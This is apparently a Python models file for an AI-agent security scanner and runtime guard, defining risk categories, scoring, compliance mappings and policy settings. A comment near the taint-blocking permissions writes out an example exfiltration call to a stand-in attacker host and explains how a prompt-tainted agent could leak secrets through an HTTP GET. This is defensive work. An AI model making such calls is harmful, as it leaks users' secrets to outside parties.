from __future__ import annotations

from dataclasses import asdict, dataclass, field
from enum import Enum
from typing import Any
import fnmatch
import hashlib
import json

from .kr_finance import kr_financial_refs as _kr_financial_refs


class Severity(str, Enum):
    LOW = "LOW"
    MEDIUM = "MEDIUM"
    HIGH = "HIGH"
    CRITICAL = "CRITICAL"

    @property
    def rank(self) -> int:
        return {"LOW": 1, "MEDIUM": 2, "HIGH": 3, "CRITICAL": 4}[self.value]


class FindingCategory(str, Enum):
    PROMPT_INJECTION = "PROMPT_INJECTION"
    TOOL_MISUSE = "TOOL_MISUSE"
    PRIVILEGE = "IDENTITY_PRIVILEGE"
    MEMORY_POISONING = "MEMORY_POISONING"
    EXCESSIVE_AGENCY = "EXCESSIVE_AGENCY"
    UNSAFE_CODE = "UNSAFE_CODE_GENERATION"
    SUPPLY_CHAIN = "SUPPLY_CHAIN"
    DATA_LEAKAGE = "DATA_LEAKAGE"
    OBSERVABILITY = "OBSERVABILITY_GAP"
    CONFIG = "SECURITY_MISCONFIGURATION"


# G3: single source of truth for OWASP ASI strings + pinned version.
# Free-text ASI labels previously drifted across analyzers/manifest; reference
# these constants so the numbering/version stays consistent everywhere.
# Aligned to the official OWASP Top 10 for Agentic Applications 2026
# (genai.owasp.org, published 2025-12). Numbering/titles match the published
# benchmark exactly; "Excessive Agency" (an OWASP LLM Top 10 item) is NOT a
# standalone 2026 ASI category and is folded into ASI02/ASI03.
OWASP_ASI_VERSION = "OWASP Top 10 for Agentic Applications (2026)"


class ASI(str, Enum):
    GOAL_HIJACK = "ASI01 Agent Goal Hijack"
    TOOL_MISUSE = "ASI02 Tool Misuse & Exploitation"
    IDENTITY_PRIVILEGE = "ASI03 Identity & Privilege Abuse"
    SUPPLY_CHAIN = "ASI04 Agentic Supply Chain Vulnerabilities"
    UNSAFE_CODE = "ASI05 Unexpected Code Execution (RCE)"
    MEMORY_POISONING = "ASI06 Memory & Context Poisoning"
    INTER_AGENT_COMMS = "ASI07 Insecure Inter-Agent Communication"
    CASCADING_FAILURE = "ASI08 Cascading Failures"
    HUMAN_TRUST = "ASI09 Human-Agent Trust Exploitation"
    ROGUE_AGENTS = "ASI10 Rogue Agents"

    def __str__(self) -> str:  # allow f-string / concatenation to emit the label
        return self.value


def asi(*items: ASI) -> str:
    """Compose one or more ASI labels into a finding's owasp_asi string."""
    return " / ".join(i.value for i in items)


ASI_CANONICAL_CODES = frozenset(m.value.split(" ", 1)[0] for m in ASI)


@dataclass(frozen=True)
class SourceLocation:
    path: str
    line: int = 1
    column: int = 1


# G6: agentic risk weight per category (autonomy / tool access / blast radius).
# Higher weight => a finding with the same base severity is prioritised more
# because it touches tool access, privilege, or multi-agent propagation.
_AGENTIC_FACTOR: dict[str, float] = {
    "TOOL_MISUSE": 1.0,
    "EXCESSIVE_AGENCY": 1.0,
    "IDENTITY_PRIVILEGE": 0.8,
    "UNSAFE_CODE_GENERATION": 0.8,
    "MEMORY_POISONING": 0.7,
    "PROMPT_INJECTION": 0.6,
    "SUPPLY_CHAIN": 0.6,
    "DATA_LEAKAGE": 0.5,
    "SECURITY_MISCONFIGURATION": 0.2,
    "OBSERVABILITY_GAP": 0.1,
}
_BASE_SEVERITY_SCORE: dict[str, float] = {"LOW": 2.0, "MEDIUM": 4.0, "HIGH": 7.0, "CRITICAL": 9.0}


def compute_aivss(severity: Severity, category: FindingCategory) -> float:
    """AIVSS 0-10: base severity + agentic factor (M15.14)."""
    base = _BASE_SEVERITY_SCORE[severity.value]
    factor = _AGENTIC_FACTOR.get(category.value, 0.3)
    return round(min(10.0, base + factor), 1)


# G9: MAESTRO 7-layer threat model (M15.13). Each finding category maps to the
# architectural layer where the threat primarily lives.
_MAESTRO_LAYER: dict[str, str] = {
    "PROMPT_INJECTION": "L1_FoundationModels",
    "UNSAFE_CODE_GENERATION": "L1_FoundationModels",
    "MEMORY_POISONING": "L2_DataOperations",
    "DATA_LEAKAGE": "L2_DataOperations",
    "TOOL_MISUSE": "L3_AgentFrameworks",
    "EXCESSIVE_AGENCY": "L3_AgentFrameworks",
    "SECURITY_MISCONFIGURATION": "L4_DeploymentInfrastructure",
    "OBSERVABILITY_GAP": "L5_EvaluationObservability",
    "IDENTITY_PRIVILEGE": "L6_SecurityCompliance",
    "SUPPLY_CHAIN": "L7_AgentEcosystem",
}
MAESTRO_LAYERS = (
    "L1_FoundationModels", "L2_DataOperations", "L3_AgentFrameworks",
    "L4_DeploymentInfrastructure", "L5_EvaluationObservability",
    "L6_SecurityCompliance", "L7_AgentEcosystem",
)

# G11: regulatory mapping (M15.26). Category -> applicable compliance clauses.
_COMPLIANCE_REFS: dict[str, list[str]] = {
    "DATA_LEAKAGE": ["GDPR Art.32", "HIPAA 164.312(a)", "EU AI Act Art.15", "NIS2 Art.21"],
    "MEMORY_POISONING": ["GDPR Art.5(1)(d)", "EU AI Act Art.10", "NIS2 Art.21"],
    "PROMPT_INJECTION": ["EU AI Act Art.15", "NIS2 Art.21"],
    "TOOL_MISUSE": ["EU AI Act Art.14", "NIS2 Art.21"],
    "EXCESSIVE_AGENCY": ["EU AI Act Art.14", "EU AI Act Art.9"],
    "IDENTITY_PRIVILEGE": ["GDPR Art.32", "HIPAA 164.312(a)(2)", "NIS2 Art.21"],
    "UNSAFE_CODE_GENERATION": ["EU AI Act Art.15", "NIS2 Art.21"],
    "SUPPLY_CHAIN": ["EU AI Act Art.15", "NIS2 Art.21(2)(d)"],
    "OBSERVABILITY_GAP": ["EU AI Act Art.12", "GDPR Art.30", "NIS2 Art.23"],
    "SECURITY_MISCONFIGURATION": ["EU AI Act Art.15", "NIS2 Art.21"],
}


def compute_maestro_layer(category: FindingCategory) -> str:
    return _MAESTRO_LAYER.get(category.value, "L3_AgentFrameworks")


def compute_compliance_refs(category: FindingCategory) -> list[str]:
    return list(_COMPLIANCE_REFS.get(category.value, []))


def compute_kr_financial_refs(category: FindingCategory) -> list[str]:
    """G12: domestic (Korean financial-sector) clauses — see `kr_finance`.

    Kept separate from `compute_compliance_refs` rather than merged into it:
    the two lists answer to different supervisors, and a report that needs
    only one jurisdiction must be able to ask for only one.
    """
    return _kr_financial_refs(category.value)


@dataclass
class SecurityFinding:
    id: str
    category: FindingCategory
    severity: Severity
    title: str
    description: str
    location: SourceLocation
    evidence: str
    owasp_asi: str
    cwe: str | None = None
    remediation: str = ""
    confidence: float = 0.8
    context: str = "active"
    aivss_score: float = 0.0

    def __post_init__(self) -> None:
        if not self.aivss_score:
            self.aivss_score = compute_aivss(self.severity, self.category)

    @property
    def maestro_layer(self) -> str:
        return compute_maestro_layer(self.category)

    @property
    def compliance_refs(self) -> list[str]:
        return compute_compliance_refs(self.category)

    @property
    def kr_financial_refs(self) -> list[str]:
        return compute_kr_financial_refs(self.category)

    def to_dict(self) -> dict[str, Any]:
        data = asdict(self)
        data["category"] = self.category.value
        data["severity"] = self.severity.value
        data["maestro_layer"] = self.maestro_layer
        data["compliance_refs"] = self.compliance_refs
        data["kr_financial_refs"] = self.kr_financial_refs
        return data


@dataclass
class ThreatNode:
    id: str
    kind: str
    label: str
    path: str
    trust_level: str = "unknown"
    permissions: list[str] = field(default_factory=list)
    data_classes: list[str] = field(default_factory=list)
    metadata: dict[str, Any] = field(default_factory=dict)


@dataclass
class ThreatEdge:
    source: str
    target: str
    kind: str
    taint: str = "unknown"


@dataclass
class AgentThreatGraph:
    nodes: list[ThreatNode] = field(default_factory=list)
    edges: list[ThreatEdge] = field(default_factory=list)

    def to_dict(self) -> dict[str, Any]:
        return {"nodes": [asdict(n) for n in self.nodes], "edges": [asdict(e) for e in self.edges]}


@dataclass
class CompilerPolicy:
    name: str = "default-agent-shield-policy"
    max_allowed_severity: Severity = Severity.MEDIUM
    fail_on_categories: list[FindingCategory] = field(default_factory=lambda: [FindingCategory.UNSAFE_CODE, FindingCategory.DATA_LEAKAGE])
    sensitive_paths: list[str] = field(default_factory=lambda: [".env", "secrets", "audit_logs", ".cs-brain", "data"])
    allowed_tool_permissions: list[str] = field(default_factory=lambda: ["read", "search", "http_get"])
    approval_required_permissions: list[str] = field(default_factory=lambda: ["exec", "filesystem_write", "network", "http_post", "write"])
    # HMAC secret for signed HITL approval tokens (issue_approval / _verify_approval).
    # None → legacy presence-only check (approval_id must exist but is unsigned);
    # set it to enforce signature + expiry + tool/permission binding. Never serialise.
    approval_secret: str | None = None
    allowed_domains: list[str] = field(default_factory=list)
    tool_arg_policies: dict[str, dict[str, dict[str, Any]]] = field(default_factory=dict)
    trusted_spiffe_domains: list[str] = field(default_factory=list)
    min_agent_trust_score: float = 0.5
    multimodal_halt_threshold: float = 0.6
    semantic_block_threshold: float = 0.75
    rate_limit_max_calls: int = 0  # 0 = disabled
    rate_limit_window_seconds: float = 60.0
    block_tainted_args: bool = True
    require_audit_log: bool = True
    require_runtime_guard: bool = True
    active_code_only: bool = False
    test_paths: list[str] = field(default_factory=lambda: ["tests/**", "test/**", "examples/**", "docs/examples/**"])
    exclude_paths: list[str] = field(default_factory=lambda: ["**/__pycache__/**", ".git/**", ".venv/**", "venv/**", "node_modules/**"])
    allow_finding_ids: list[str] = field(default_factory=list)
    allow_path_patterns: list[str] = field(default_factory=list)
    # New fields are appended at the end so positional construction of the
    # pre-existing fields keeps binding the same way (backward compatibility).
    # Deny-by-default HITL: when True and no ``approval_secret`` is configured,
    # an unsigned approval is rejected instead of trust-the-caller pass-through.
    # Default False preserves legacy behaviour (flagged ``approval_unsigned``).
    require_signed_approval: bool = False
    # Runtime memory/RAG write provenance gate (G1 runtime companion to the
    # static analyzer). When True, guard_memory_write rejects writes lacking
    # provenance; agent-generated content ranks below human-approved.
    require_memory_provenance: bool = True
    trusted_memory_trust_levels: list[str] = field(default_factory=lambda: ["human", "human_approved", "system", "signed"])
    # ── PDF gap closure (v0.3.0). Appended at the end so positional
    # construction of every pre-existing field keeps binding identically
    # (the backward-compat lesson from the require_signed_approval insert).
    #
    # 5.3 #23 — tool results are untrusted text; cap and inspect before they
    # reach the model. 0 disables the length cap.
    tool_result_max_chars: int = 20000
    # 5.3 #20/#22 — once the context is tainted, these permission classes are
    # blocked (외부 전송 · 파괴적 작업 · 비밀 접근) regardless of approval state.
    #
    # ``http_get`` belongs here even though it reads: a GET carries data outward
    # in its URL, so it is an egress channel, not a local read. Leaving it out
    # made the whole taint rule unreachable on a default policy — this list and
    # ``allowed_tool_permissions`` were *disjoint sets*, so every permission a
    # default guard allows was taint-exempt and every permission taint blocked
    # was already ACL-denied. A tainted flow could exfiltrate with
    # ``http_get("https://attacker/?leak=<secret>")`` and no reason was recorded.
    #
    # ``read``/``search`` are deliberately NOT here: they are local reads, and
    # 5.3 #3 scopes the post-taint block to 외부 전송 · 파괴적 작업 · 비밀 접근.
    # Blocking them would halt an agent after its first external fetch.
    tainted_blocked_permissions: list[str] = field(
        default_factory=lambda: [
            "network", "http_get", "http_post", "exec",
            "filesystem_write", "write", "delete", "secret_read",
        ]
    )
    # 3.2 — MCP tool annotations are hints, not guarantees. When a caller
    # *declares* hints, any field it left out is treated as the unsafe value
    # ("쓰기 가능·파괴적·비멱등·외부 접촉" — the spec's own conservative default)
    # and the resulting requirements are enforced.
    conservative_tool_hints: bool = True
    # Tools that declare no hints at all only get a non-blocking advisory, so
    # existing call sites keep working (same gradual-adoption shape as
    # tool_arg_policies). Flip this on to make undeclared risk metadata a hard
    # block — the strict reading of 3.2.
    require_declared_tool_hints: bool = False
    # 3.1 #17 — a non-idempotent change tool must carry an idempotency key.
    # Applies to hint-declaring calls; see require_declared_tool_hints above.
    require_idempotency_key: bool = True
    # 5.5 — replay protection for HITL approvals (needs a shared state store to
    # be meaningful across workers).
    approval_single_use: bool = False
    # ASI04 — HMAC secret for real MCP manifest signatures. None keeps the
    # legacy keyless checksum, which is now reported as weak rather than valid.
    manifest_secret: str | None = None
    require_signed_manifest: bool = False
    # ── KISA/과기정통부 『AI 보안 위협 대응 매뉴얼』(2026-07) 모델 계층.
    #
    # 🔴 마지막 필드다. 신규 필드는 **반드시 이 아래**에 추가할 것 — 사이에
    # 끼우면 기존 positional 호출자의 인자가 한 칸씩 밀려 보안 설정이 엉뚱한
    # 필드에 바인딩된다. 이 필드 자신이 그 회귀를 한 번 냈다(2026-08-06 Codex
    # 적대적 리뷰에서 적발): `tainted_blocked_permissions` 뒤가 클래스 끝인 줄
    # 알고 넣었는데 뒤에 보안 필드 6개가 더 있었다. "맨 끝"은 눈으로 보지 말고
    # `dataclasses.fields()`로 확인할 것.
    #
    # M02 벡터DB·임베딩 유출 / M03 시스템 프롬프트 유출 / M04 모델 유출.
    # 기존 출력 가드는 자격증명과 개인정보만 알아서, 크리덴셜을 담지 않은
    # *자산* 유출은 그대로 통과했다.
    #
    # 기본 False: 탐지는 항상 돌지만 차단은 opt-in — 정상 임베딩 export나
    # eval 로깅 도구가 같은 shape를 낸다. ``RuntimeGuard.kisa()``가 켠다.
    block_sensitive_disclosure: bool = False
    # ── Observe-only (shadow) runtime.
    #
    # `analyzers.py` requires the projects it scans to roll a guard out through
    # shadow → canary → rollback, while the guard itself had no way to run in
    # shadow: enabling it blocked immediately, so the only way to learn what a
    # new policy would reject was to reject it. With this on, a decision that
    # would have blocked is returned as allowed and the verdict is recorded in
    # `metadata` (`observe_only`, `would_block`, `observe_only_reasons`) for the
    # audit trail.
    #
    # 🔴 The kill switch is exempt and keeps blocking. An emergency stop that
    # can be put into "observe" mode is not an emergency stop, and the operator
    # tripping it is not migrating a policy.
    #
    runtime_observe_only: bool = False
    # Re-check tool arguments immediately before the handler runs, against a
    # barrier taken when `authorize_tool` allowed them (SECURITY-EVIDENCE gap 2).
    #
    # `authorize_tool` inspects the arguments as they are when it runs; between
    # that verdict and `fn(**args)` sit the loop, rate-limit and budget guards,
    # and the registry's defensive copy is shallow — a nested value stays shared
    # with whoever passed it in. Mutate `args["order"]["amount"]` in that window
    # and the executed call was never the authorised call.
    #
    # On by default: an argument changing between authorisation and dispatch is
    # a bug in every scenario, so the failure it causes is the one worth having.
    # Turn it off only to restore the pre-0.3.3 behaviour under an incident.
    #
    # 🔴 Last field — see the warning above `block_sensitive_disclosure`. Append
    # below this line and verify with `dataclasses.fields()`, not by eye.
    runtime_reverify_before_dispatch: bool = True
    # False = the scanned project is untrusted. Nothing it contains may exempt it: inline
    # ``nosec``/``agentshield: ignore`` markers, "detector rule" wording, test/excluded paths and
    # skipped directory names are all ignored, so the author of the input cannot silence a finding.
    honor_source_exemptions: bool = True

    def is_test_path(self, rel_path: str) -> bool:
        return self.honor_source_exemptions and _matches_any(rel_path, self.test_paths)

    def is_excluded_path(self, rel_path: str) -> bool:
        return self.honor_source_exemptions and _matches_any(rel_path, self.exclude_paths)

    def is_allowed_path(self, rel_path: str) -> bool:
        return _matches_any(rel_path, self.allow_path_patterns)


def _matches_any(rel_path: str, patterns: list[str]) -> bool:
    normalized = rel_path.replace("\\", "/")
    for pattern in patterns:
        pat = pattern.replace("\\", "/")
        # ``venv/**`` is the directory, not every name that starts with it (``venv_x.py``).
        base = pat.rstrip("/*")
        if fnmatch.fnmatch(normalized, pat) or (base and (normalized == base or normalized.startswith(base + "/"))):
            return True
    return False


@dataclass
class ShieldReport:
    target: str
    policy: CompilerPolicy
    graph: AgentThreatGraph
    findings: list[SecurityFinding]
    skill_knowledge: dict[str, Any] = field(default_factory=dict)
    generated_at: str = ""

    @property
    def active_findings(self) -> list[SecurityFinding]:
        return [f for f in self.findings if f.context == "active"]

    @property
    def risk_score(self) -> int:
        weights = {Severity.LOW: 1, Severity.MEDIUM: 3, Severity.HIGH: 7, Severity.CRITICAL: 12}
        return sum(weights[f.severity] for f in self.findings)

    @property
    def maestro_summary(self) -> dict[str, int]:
        summary = {layer: 0 for layer in MAESTRO_LAYERS}
        for f in self.findings:
            summary[f.maestro_layer] = summary.get(f.maestro_layer, 0) + 1
        return summary

    @property
    def compliance_summary(self) -> dict[str, int]:
        summary: dict[str, int] = {}
        for f in self.findings:
            for ref in f.compliance_refs:
                framework = ref.split(" ", 1)[0]
                summary[framework] = summary.get(framework, 0) + 1
        return summary

    @property
    def kr_compliance_summary(self) -> dict[str, int]:
        """G12: findings per domestic law. Counts findings, not clauses — two
        breaches of the same law by one finding would otherwise read as two."""
        summary: dict[str, int] = {}
        for f in self.findings:
            laws = {ref.split(" ", 1)[0] for ref in f.kr_financial_refs}
            for law in laws:
                summary[law] = summary.get(law, 0) + 1
        return summary

    @property
    def status(self) -> str:
        gated_findings = self.active_findings if self.policy.active_code_only else self.findings
        if any(f.severity == Severity.CRITICAL for f in gated_findings):
            return "FAIL"
        if any(f.severity.rank > self.policy.max_allowed_severity.rank for f in gated_findings):
            return "FAIL"
        if any(f.category in self.policy.fail_on_categories and f.severity.rank >= Severity.MEDIUM.rank for f in gated_findings):
            return "FAIL"
        return "PASS"

    def report_id(self) -> str:
        payload = json.dumps({"target": self.target, "findings": [f.id for f in self.findings]}, sort_keys=True)
        return "ASR-" + hashlib.sha256(payload.encode()).hexdigest()[:12].upper()

    def to_dict(self) -> dict[str, Any]:
        return {
            "target": self.target,
            "policy": {
                "name": self.policy.name,
                "max_allowed_severity": self.policy.max_allowed_severity.value,
                "fail_on_categories": [c.value for c in self.policy.fail_on_categories],
                "sensitive_paths": self.policy.sensitive_paths,
                "allowed_tool_permissions": self.policy.allowed_tool_permissions,
                "approval_required_permissions": self.policy.approval_required_permissions,
                "allowed_domains": self.policy.allowed_domains,
                "tool_arg_policies": self.policy.tool_arg_policies,
                "trusted_spiffe_domains": self.policy.trusted_spiffe_domains,
                "min_agent_trust_score": self.policy.min_agent_trust_score,
                "multimodal_halt_threshold": self.policy.multimodal_halt_threshold,
                "semantic_block_threshold": self.policy.semantic_block_threshold,
                "rate_limit_max_calls": self.policy.rate_limit_max_calls,
                "rate_limit_window_seconds": self.policy.rate_limit_window_seconds,
                "block_tainted_args": self.policy.block_tainted_args,
                "require_audit_log": self.policy.require_audit_log,
                "require_runtime_guard": self.policy.require_runtime_guard,
                "active_code_only": self.policy.active_code_only,
                "test_paths": self.policy.test_paths,
                "exclude_paths": self.policy.exclude_paths,
                "allow_finding_ids": self.policy.allow_finding_ids,
                "allow_path_patterns": self.policy.allow_path_patterns,
            },
            "status": self.status,
            "risk_score": self.risk_score,
            "maestro_summary": self.maestro_summary,
            "compliance_summary": self.compliance_summary,
            "kr_compliance_summary": self.kr_compliance_summary,
            "finding_count": len(self.findings),
            "active_finding_count": len(self.active_findings),
            "findings": [f.to_dict() for f in self.findings],
            "graph": self.graph.to_dict(),
            "skill_knowledge": self.skill_knowledge,
            "generated_at": self.generated_at,
            "owasp_asi_version": OWASP_ASI_VERSION,
            "report_id": self.report_id(),
        }

    def to_json(self) -> str:
        return json.dumps(self.to_dict(), ensure_ascii=False, indent=2)
